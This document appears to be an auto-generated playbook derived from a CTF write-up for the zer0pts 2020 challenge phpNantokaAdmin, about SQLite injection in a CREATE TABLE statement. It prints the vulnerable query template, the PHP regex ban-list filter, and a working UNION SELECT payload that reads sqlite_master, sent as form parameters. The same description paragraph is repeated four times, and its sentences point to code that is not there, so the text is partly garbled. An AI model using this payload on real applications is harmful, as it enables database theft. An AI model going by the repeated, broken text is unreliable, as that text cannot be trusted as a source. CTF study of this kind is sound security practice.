# phpNantokaAdmin

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0413A2A935BE763C`
> Repository: perfectblue/ctf-writeups
> Original path: 2020/zer0pts-2020/phpNantokaAdmin/README.md
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2020/zer0pts-2020/phpNantokaAdmin/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `scripting`
**Platform:** 2020
**Difficulty:** 

## Description

Very interesting challenge: SQLite injection like this: Each of those injections are limited to 32 chars and have to pass the following regex: Solution is to use CREATE TABLE ... SELECT statement which populates the new table with the content from the select statement. Use the [] keywords to wrap the irrelevant stuff into an alias and create a valid query: The query becomes

## Concept

Very interesting challenge: SQLite injection like this: Each of those injections are limited to 32 chars and have to pass the following regex: Solution is to use CREATE TABLE ... SELECT statement which populates the new table with the content from the select statement. Use the [] keywords to wrap the irrelevant stuff into an alias and create a valid query: The query becomes

## Objective

Reproduce the documented solution for phpNantokaAdmin and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- phpNantokaAdmin
- phpNantokaAdmin (command 2)
- phpNantokaAdmin (command 3)

## Phases

### analysis: phpNantokaAdmin

Very interesting challenge: SQLite injection like this: Each of those injections are limited to 32 chars and have to pass the following regex: Solution is to use CREATE TABLE ... SELECT statement which populates the new table with the content from the select statement. Use the [] keywords to wrap the irrelevant stuff into an alias and create a valid query: The query becomes

Documented artifact:
CREATE TABLE {injection} (dummy1 TEXT, dummy2 TEXT, `{injection_2}` {injection_3}, ...)

**Expected:** CREATE TABLE neko as select 1 as [ (dummy1 TEXT, dummy2 TEXT, `] UniOn Select sql as ` lol, ` from sqlite_master;` XXXXXX);

### analysis: phpNantokaAdmin (command 2)

Very interesting challenge: SQLite injection like this: Each of those injections are limited to 32 chars and have to pass the following regex: Solution is to use CREATE TABLE ... SELECT statement which populates the new table with the content from the select statement. Use the [] keywords to wrap the irrelevant stuff into an alias and create a valid query: The query becomes

```php
function is_valid($string) {
  $banword = [
    // comment out, calling function...
    "[\"#'()*,\\/\\\\`-]"
  ];
  $regexp = '/' . implode('|', $banword) . '/i';
  if (preg_match($regexp, $string)) {
    return false;
  }
  return true;
}
```

**Expected:** CREATE TABLE neko as select 1 as [ (dummy1 TEXT, dummy2 TEXT, `] UniOn Select sql as ` lol, ` from sqlite_master;` XXXXXX);

### analysis: phpNantokaAdmin (command 3)

Very interesting challenge: SQLite injection like this: Each of those injections are limited to 32 chars and have to pass the following regex: Solution is to use CREATE TABLE ... SELECT statement which populates the new table with the content from the select statement. Use the [] keywords to wrap the irrelevant stuff into an alias and create a valid query: The query becomes

Documented artifact:
table_name=neko as select 1 as [&columns[0][name]=] UniOn Select sql as &columns[0][type]=lol&columns[1][name]= from sqlite_master;&columns[1][type]=XXXXXX

**Expected:** CREATE TABLE neko as select 1 as [ (dummy1 TEXT, dummy2 TEXT, `] UniOn Select sql as ` lol, ` from sqlite_master;` XXXXXX);

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2020/zer0pts-2020/phpNantokaAdmin/README.md`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2020/zer0pts-2020/phpNantokaAdmin/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
